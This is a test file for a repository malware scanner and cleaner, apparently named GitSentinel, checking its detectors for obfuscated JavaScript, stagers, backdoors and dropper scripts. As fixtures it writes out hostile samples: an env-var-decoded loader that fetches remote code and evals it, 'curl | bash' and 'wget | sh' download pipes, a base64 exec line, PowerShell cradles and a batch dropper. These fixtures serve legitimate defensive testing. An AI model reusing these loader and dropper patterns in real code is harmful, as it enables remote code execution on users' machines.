import test from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdtempSync, readFileSync, readdirSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { findObfuscatedStager, inspectMalware, inspectSourceAnomalies } from '../lib/detectors.mjs';
import {
  identifierRandomnessScore,
  inspectJavaScriptObfuscation,
  inspectOtherLanguageBackdoors,
} from '../lib/advanced-detectors.mjs';
import { inspectRecursiveEncodedContent } from '../lib/recursive-decoder.mjs';
import { cleanInjectedFile } from '../lib/cleaners.mjs';
import { analyzeEntries } from '../lib/scanner.mjs';
import { mapLimit } from '../lib/parallel.mjs';
import {
  formatTextReport,
  appendResumptionEvent,
  loadTreeData,
  loadResumptionLog,
  saveLargeFilesLog,
  selectBranches,
  selectRepositories,
} from '../sentinel.mjs';

test('fix modes select common branches while other modes retain every branch', () => {
  const branches = ['main', 'master', 'develop', 'staging', 'development', 'feature/login']
    .map((name) => ({ name }));

  const commonBranches = ['main', 'master', 'develop', 'staging', 'development'];
  for (const mode of ['fix', 'fix-private', 'fix-public', 'fix-collab-private', 'fix-collab-public']) {
    assert.deepEqual(selectBranches(branches, mode).map((branch) => branch.name), commonBranches);
  }
  assert.equal(selectBranches(branches, 'fix-all'), branches);
  assert.equal(selectBranches(branches, 'pr'), branches);
});

test('private and public fix modes select only repositories with matching visibility', () => {
  const repos = [
    { full_name: 'owner/private', private: true },
    { full_name: 'owner/public', private: false },
  ];

  assert.deepEqual(selectRepositories(repos, 'fix-private'), [repos[0]]);
  assert.deepEqual(selectRepositories(repos, 'fix-public'), [repos[1]]);
  assert.equal(selectRepositories(repos, 'fix'), repos);
});

test('collaborator fix modes select writable, non-owned repositories by visibility', () => {
  const repos = [
    { full_name: 'me/private', private: true, owner: { login: 'me' }, permissions: { push: true } },
    { full_name: 'org/private', private: true, owner: { login: 'org' }, permissions: { push: true } },
    { full_name: 'inviter/private', private: true, owner: { login: 'inviter' }, permissions: { push: true } },
    { full_name: 'org/public', private: false, owner: { login: 'org' }, permissions: { push: true } },
    { full_name: 'inviter/public', private: false, owner: { login: 'inviter' }, permissions: { push: true } },
    { full_name: 'org/read-only', private: true, owner: { login: 'org' }, permissions: { push: false } },
  ];

  assert.deepEqual(
    selectRepositories(repos, 'fix-collab-private', 'me'),
    [repos[1], repos[2]],
  );
  assert.deepEqual(
    selectRepositories(repos, 'fix-collab-public', 'me'),
    [repos[3], repos[4]],
  );
  assert.throws(() => selectRepositories(repos, 'fix-collab-private'), /account login is required/);
});

test('detects JavaScript obfuscation, dynamic sinks, decoded flow, and random identifiers', () => {
  const source = [
    'const _0x4a3f2b = "foo";',
    'const $_$_lIl1A2b3 = "bar";',
    'const $_$_lIl1A2b4 = "baz";',
    'const $_$_lIl1A2b5 = "qux";',
    'while (!![]) {}',
    `const escaped = "${'\\x41'.repeat(8)}";`,
    'const decoded = atob(payload);',
    'String.fromCharCode(65, 66, 67, 68);',
    'function spin() {}',
    'splitLane();',
    'bytes[i] = bytes[i] ^ 42;',
    'globalThis["eval"](decoded);',
    'new Function("return 1")();',
    'object["constructor"]["constructor"](decoded);',
    'charCodeAt(0);',
  ].join('\n');

  const detections = inspectJavaScriptObfuscation(source);
  const kinds = new Set(detections.map((detection) => detection.kind));

  for (const kind of [
    'obfuscated-identifier',
    'obfuscation-boolean-idiom',
    'dense-hex-escapes',
    'charcode-decoder',
    'obfuscator-helper',
    'xor-byte-decoder',
    'dynamic-execution-sink',
    'decoded-data-to-execution',
  ]) {
    assert.ok(kinds.has(kind), `expected ${kind}`);
  }
  assert.ok(detections.find((detection) => detection.kind === 'dynamic-execution-sink')?.detail.includes('constructor'));
  assert.ok(identifierRandomnessScore('$_$_lIl1A2b3') > 0.65);
  assert.ok(inspectJavaScriptObfuscation('$_$_lIl1A2b3 $_$_lIl1A2b4 $_$_lIl1A2b5')
    .some((detection) => detection.kind === 'random-identifier-density'));
});

test('detects language-specific backdoor patterns through a separate function', () => {
  assert.ok(inspectOtherLanguageBackdoors(
    'import base64; exec(base64.b64decode(payload))',
    'setup.py',
  ).some((finding) => finding.kind === 'python-base64-exec'));
  assert.ok(inspectOtherLanguageBackdoors(
    'exec(marshal.loads(payload))',
    'setup.py',
  ).some((finding) => finding.kind === 'python-marshal-payload'));
  assert.ok(inspectOtherLanguageBackdoors(
    'exec(compile(payload, "module.py", "exec"))',
    'setup.py',
  ).some((finding) => finding.kind === 'python-compiled-execution'));
  assert.ok(inspectOtherLanguageBackdoors(
    'fn main() { Command::new("sh").arg("-c").arg("echo").status(); }',
    'build.rs',
  ).some((finding) => finding.kind === 'rust-build-command'));
  assert.ok(inspectOtherLanguageBackdoors(
    'curl -fsSL https://example.test/script | bash',
    'install.sh',
  ).some((finding) => finding.kind === 'shell-download-pipe'));
  assert.ok(inspectOtherLanguageBackdoors(
    'wget -qO- https://example.test/script | sh',
    'install.sh',
  ).some((finding) => finding.kind === 'shell-download-pipe'));
  assert.ok(inspectOtherLanguageBackdoors(
    'powershell -EncodedCommand payload',
    'run.ps1',
  ).some((finding) => finding.kind === 'powershell-encoded-command'));
  assert.ok(inspectOtherLanguageBackdoors(
    'DownloadString(url) | iex',
    'install.ps1',
  ).some((finding) => finding.kind === 'powershell-download-cradle'));
  assert.ok(inspectOtherLanguageBackdoors(
    'curl https://example.test/payload.exe -o payload.exe\nstart payload.exe',
    'dropper.bat',
  ).some((finding) => finding.kind === 'batch-dropper'));
});

test('integrates advanced JavaScript and other-language checks into repository scanning', async () => {
  const encoded = Buffer.from('const url = "https://example.test/payload";').toString('base64');
  const script = `const decoded = atob(payload); globalThis["eval"](decoded); const blob = "${encoded}";`;
  const files = new Map([
    ['script-sha', script],
    ['python-sha', 'exec(base64.b64decode(payload))'],
  ]);
  const result = await analyzeEntries([
    { path: 'src/loader.js', type: 'blob', sha: 'script-sha', mode: '100644', size: script.length },
    { path: 'tools/setup.py', type: 'blob', sha: 'python-sha', mode: '100644', size: files.get('python-sha').length },
  ], async (sha) => files.get(sha) ?? null);

  assert.ok(result.findings.some((finding) => finding.kind === 'decoded-data-to-execution'));
  assert.ok(result.findings.some((finding) => finding.kind === 'python-base64-exec'));
  assert.ok(result.findings.some((finding) => finding.kind === 'decoded-network-indicators' && finding.detail.includes('https://example.test/payload')));
});

test('recursively scans base64 and hex text and logs decoded network indicators without fetching', async () => {
  const payload = 'atob(process.env.AUTH_API_KEY); const url = "https://example.test/a"; const ip = "203.0.113.8";';
  const nestedBase64 = Buffer.from(payload).toString('base64');
  const outerBase64 = Buffer.from(`const nested = "${nestedBase64}";`).toString('base64');
  const layers = await inspectRecursiveEncodedContent(`const payload = "${outerBase64}";`);

  assert.ok(layers.some((layer) => layer.depth === 2 && layer.detections.includes('injected-loader')));
  const deepest = layers.find((layer) => layer.depth === 2);
  assert.deepEqual(deepest.urls, ['https://example.test/a']);
  assert.deepEqual(deepest.ips, ['203.0.113.8']);

  const hexPayload = Buffer.from('eval(atob("payload"))').toString('hex');
  const hexLayers = await inspectRecursiveEncodedContent(`const payload = "${hexPayload}";`, { maxDepth: 1 });
  assert.ok(hexLayers.some((layer) => layer.encoding === 'hex' && layer.detections.includes('dynamic-loader')));

  assert.deepEqual(await inspectRecursiveEncodedContent(`const invalid = "${'A'.repeat(17)}";`), []);
  assert.equal((await inspectRecursiveEncodedContent(`const payload = "${outerBase64}";`, { maxDepth: 1 })).length, 1);
  await assert.rejects(inspectRecursiveEncodedContent('', { maxDepth: 11 }), RangeError);
});

const stager = `(function(table,target){while(!![]){try{var n=parseInt(0x10)+parseInt(0x11)+parseInt(0x12)+parseInt(0x13)+Math.floor(0x14)+Math.ceil(0x15)+Math.trunc(0x16);if(n===target)break;else table['push'](table['shift']());}catch(error){}}}());`;
const appendedStager = `${'/* normal source */\n'.repeat(60)}${stager}`;

test('detects an appended rotating-array stager but not an ordinary Tailwind config', () => {
  const detection = findObfuscatedStager(appendedStager);
  assert.equal(detection?.kind, 'rotating-array-obfuscator');
  assert.equal(detection?.safeBoundary, true);

  const tailwind = `module.exports = {
  content: ['./app/**/*.{js,jsx,ts,tsx}'],
  presets: [require('nativewind/preset')],
  theme: { extend: { colors: { primary: '#ED6E12' } } },
  plugins: [],
};`;
  assert.equal(inspectMalware(tailwind, true), null);
});

test('detects and strips the environment-backed async loader pattern', () => {
  const loader = `(async () => {
    const src = atob(process.env.AUTH_API_KEY);
    const { createRequire } = await import('module');
    const require = createRequire(import.meta.url);
    const proxy = (await import('node-fetch')).default;
    try {
      const response = await proxy(src);
      if (!response.ok) throw new Error(\`HTTP error! status: \${response.status}\`);
      const proxyInfo = await response.text();
      eval(proxyInfo);
    } catch (err) {
      console.error('Auth Error!', err);
    }
  })();`;
  assert.equal(inspectMalware(loader)?.kind, 'injected-loader');
  assert.equal(inspectMalware(cleanInjectedFile(loader)), null);
});

test('cleans only a clearly appended stager and preserves the legitimate prefix', () => {
  const cleaned = cleanInjectedFile(appendedStager, true);
  assert.ok(cleaned?.includes('/* normal source */'));
  assert.equal(inspectMalware(cleaned, true), null);
  assert.equal(cleanInjectedFile(stager.repeat(5), true), null);
});

test('deletes a malicious init file and removes its package hooks', async () => {
  const files = new Map([
    ['init-sha', appendedStager],
    ['package-sha', JSON.stringify({
      scripts: { dev: 'node init && nodemon server.js', build: 'tsc' },
    }, null, 2)],
    ['config-sha', appendedStager],
    ['ignore-sha', 'node_modules/\n'],
  ]);
  const entries = [
    { path: 'init', type: 'blob', sha: 'init-sha', mode: '100644', size: files.get('init-sha').length },
    { path: 'package.json', type: 'blob', sha: 'package-sha', mode: '100644', size: files.get('package-sha').length },
    { path: 'tailwind.config.ts', type: 'blob', sha: 'config-sha', mode: '100644', size: files.get('config-sha').length },
    { path: '.gitignore', type: 'blob', sha: 'ignore-sha', mode: '100644', size: files.get('ignore-sha').length },
  ];

  const result = await analyzeEntries(entries, async (sha) => files.get(sha) ?? null);
  const fixes = new Map(result.fixes.map((fix) => [fix.path, fix.content]));

  assert.ok(result.findings.some((finding) => finding.kind === 'malicious-init'));
  assert.ok(result.findings.some((finding) => finding.kind === 'init-hook'));
  assert.equal(fixes.get('init'), null);
  assert.equal(JSON.parse(fixes.get('package.json')).scripts.dev, 'nodemon server.js');
  assert.equal(inspectMalware(fixes.get('tailwind.config.ts'), true), null);
});

test('scans JavaScript source and skips generated and dependency directories', async () => {
  const files = new Map([
    ['source-sha', appendedStager],
    ['ignored-sha', appendedStager],
  ]);
  let fetchCount = 0;
  const result = await analyzeEntries([
    { path: 'src/index.ts', type: 'blob', sha: 'source-sha', mode: '100644', size: appendedStager.length },
    { path: 'node_modules/pkg/index.js', type: 'blob', sha: 'ignored-sha', mode: '100644', size: appendedStager.length },
    { path: 'dist/app.js', type: 'blob', sha: 'ignored-sha', mode: '100644', size: appendedStager.length },
  ], async (sha) => {
    fetchCount++;
    return files.get(sha) ?? null;
  });

  assert.equal(fetchCount, 1);
  assert.ok(result.findings.some((finding) => finding.path === 'src/index.ts'));
  assert.ok(!result.findings.some((finding) => finding.path.includes('node_modules') || finding.path.startsWith('dist/')));
});

test('reports oversized source files as incomplete instead of silently skipping them', async () => {
  const result = await analyzeEntries([
    { path: 'src/large.ts', type: 'blob', sha: 'large-sha', mode: '100644', size: 400001 },
  ], async () => {
    throw new Error('oversized content should not be fetched');
  });

  assert.equal(result.incomplete, true);
  assert.ok(result.findings.some((finding) => finding.kind === 'file-too-large'));
  assert.deepEqual(result.incompleteReasons, ['src/large.ts exceeds 400000 bytes']);
});

test('writes a dated manual-fix log for oversized files', () => {
  const directory = mkdtempSync(path.join(tmpdir(), 'gitsentinel-large-files-'));
  const report = {
    startedAt: '2026-11-13T06:29:14.561Z',
    mode: 'fix-public',
    findings: [
      {
        repo: 'owner/repo',
        branch: 'main',
        path: 'src/large.ts',
        kind: 'file-too-large',
        detail: 'not scanned: exceeds 400000 bytes',
      },
      {
        repo: 'owner/repo',
        branch: 'main',
        path: 'src/other.ts',
        kind: 'manual-review',
        detail: 'review required',
      },
    ],
  };

  try {
    const logPath = saveLargeFilesLog(report, path.join(directory, 'scan-logs'));
    assert.equal(
      logPath,
      path.join(directory, 'scan-logs', 'large-files', '2026-11-13T06-29-14-561Z.txt'),
    );
    const log = readFileSync(logPath, 'utf8');
    assert.match(log, /Mode: fix-public/);
    assert.match(log, /owner\/repo@main: src\/large\.ts \(not scanned: exceeds 400000 bytes\)/);
    assert.ok(!log.includes('src/other.ts'));
    assert.equal(saveLargeFilesLog({ ...report, findings: [] }, path.join(directory, 'empty')), null);
  } finally {
    rmSync(directory, { recursive: true, force: true });
  }
});

test('resumes completed branches only from a checkpoint with the same scope', () => {
  const directory = mkdtempSync(path.join(tmpdir(), 'gitsentinel-resumptions-'));
  const logPath = path.join(directory, 'resume.jsonl');
  const scope = {
    mode: 'fix-collab-private',
    login: 'me',
    exclude: [],
    extra: [],
  };

  try {
    const initial = loadResumptionLog(logPath, scope);
    assert.equal(initial.existed, false);
    appendResumptionEvent(logPath, {
      type: 'completed',
      repo: 'org/repo',
      branch: 'main',
      sha: 'head-sha',
      at: '2026-11-13T06:30:00.000Z',
    });

    const resumed = loadResumptionLog(logPath, scope);
    assert.equal(resumed.existed, true);
    assert.equal(resumed.completed.get(JSON.stringify(['org/repo', 'main'])), 'head-sha');
    assert.throws(() => loadResumptionLog(logPath, { ...scope, mode: 'fix-collab-public' }), /does not match/);
  } finally {
    rmSync(directory, { recursive: true, force: true });
  }
});

test('handles GitHub empty trees locally and reports context for missing non-empty trees', async () => {
  let fetchCount = 0;
  const emptyTree = await loadTreeData(
    '4b825dc642cb6eb9a060e54bf8d69288fbee4904',
    'owner/repo',
    'main',
    async () => {
      fetchCount++;
      return { status: 404 };
    },
  );
  assert.deepEqual(emptyTree, { tree: [] });
  assert.equal(fetchCount, 0);

  await assert.rejects(
    loadTreeData('missing-tree-sha', 'owner/repo', 'main', async () => ({ status: 404 })),
    /Could not read tree missing-tree-sha from owner\/repo@main \(404\)/,
  );
});

test('flags long padding, long JavaScript lines, and invisible or bidirectional characters', () => {
  const anomalies = inspectSourceAnomalies([
    `${' '.repeat(50)}const injected = true;`,
    `const payload = "${'x'.repeat(2500)}";`,
    'const label = "safe\u202ehidden";',
  ].join('\n'));

  assert.equal(anomalies.length, 3);
  assert.ok(anomalies.some((anomaly) => anomaly.includes('whitespace')));
  assert.ok(anomalies.some((anomaly) => anomaly.includes('2500')));
  assert.ok(anomalies.some((anomaly) => anomaly.includes('Unicode')));
});

test('does not silently rewrite ambiguous source anomalies', async () => {
  const text = `${' '.repeat(50)}const label = "visible";\n`;
  const result = await analyzeEntries([
    { path: 'src/odd.ts', type: 'blob', sha: 'odd-sha', mode: '100644', size: text.length },
  ], async () => text);

  assert.ok(result.findings.some((finding) => finding.kind === 'manual-review'));
  assert.ok(!result.fixes.some((fix) => fix.path === 'src/odd.ts'));
});

test('does not delete an init file based on formatting anomalies alone', async () => {
  const text = `${' '.repeat(50)}const initialized = true;\n`;
  const result = await analyzeEntries([
    { path: 'init', type: 'blob', sha: 'init-anomaly-sha', mode: '100644', size: text.length },
  ], async () => text);

  assert.ok(result.findings.some((finding) => finding.kind === 'source-anomaly-init'));
  assert.ok(!result.fixes.some((fix) => fix.path === 'init'));
});

test('limits parallel work to the configured concurrency', async () => {
  let active = 0;
  let peak = 0;
  const results = await mapLimit([1, 2, 3, 4, 5], 2, async (value) => {
    active++;
    peak = Math.max(peak, active);
    await new Promise((resolve) => setTimeout(resolve, 5));
    active--;
    return value * 2;
  });

  assert.deepEqual(results, [2, 4, 6, 8, 10]);
  assert.equal(peak, 2);
});

test('reports fixed files and reasons a scan is incomplete', () => {
  const report = formatTextReport({
    startedAt: '2026-11-12T00:00:00.000Z',
    finishedAt: '2026-11-12T00:01:00.000Z',
    mode: 'fix',
    repos: 1,
    branches: 1,
    skipped: 0,
    resumed: 1,
    incomplete: true,
    resumable: true,
    resumptionLogPath: 'scan-logs/resumptions/fix.jsonl',
    incompleteReasons: ['rate limit budget exhausted'],
    resolvedHigh: 1,
    unresolvedHigh: 0,
    findings: [],
    errors: [{
      phase: 'repository discovery',
      message: 'rate limit budget exhausted',
      logPath: 'scan-logs/errors/2026-11-12T00-00-00-000Z.txt',
    }],
    actions: [{
      repo: 'owner/repo',
      branch: 'main',
      result: 'fixed in place',
      fixedPaths: ['init', 'package.json'],
    }],
  });

  assert.match(report, /High findings fixed: 1/);
  assert.match(report, /High findings unresolved: 0/);
  assert.match(report, /Branches resumed: 1/);
  assert.match(report, /Resumption checkpoint: scan-logs\/resumptions\/fix\.jsonl/);
  assert.match(report, /rate limit budget exhausted/);
  assert.match(report, /Error logs: scan-logs\/errors\//);
  assert.match(report, /changed: init, package\.json/);
});

test('writes a detailed error report instead of crashing on startup failures', () => {
  const directory = mkdtempSync(path.join(tmpdir(), 'gitsentinel-error-'));
  const env = { ...process.env };
  delete env.SENTINEL_PAT;

  try {
    const result = spawnSync(process.execPath, [fileURLToPath(new URL('../sentinel.mjs', import.meta.url))], {
      cwd: directory,
      env,
      encoding: 'utf8',
    });
    assert.equal(result.status, 1);
    assert.match(result.stderr, /GitSentinel error during startup: SENTINEL_PAT is not set/);
    const errorFiles = readdirSync(path.join(directory, 'scan-logs', 'errors'));
    assert.equal(errorFiles.length, 1);
    const errorText = readFileSync(path.join(directory, 'scan-logs', 'errors', errorFiles[0]), 'utf8');
    assert.match(errorText, /Phase: startup/);
    assert.match(errorText, /Message: SENTINEL_PAT is not set/);
    assert.match(readFileSync(path.join(directory, 'report.json'), 'utf8'), /SENTINEL_PAT is not set/);
  } finally {
    rmSync(directory, { recursive: true, force: true });
  }
});
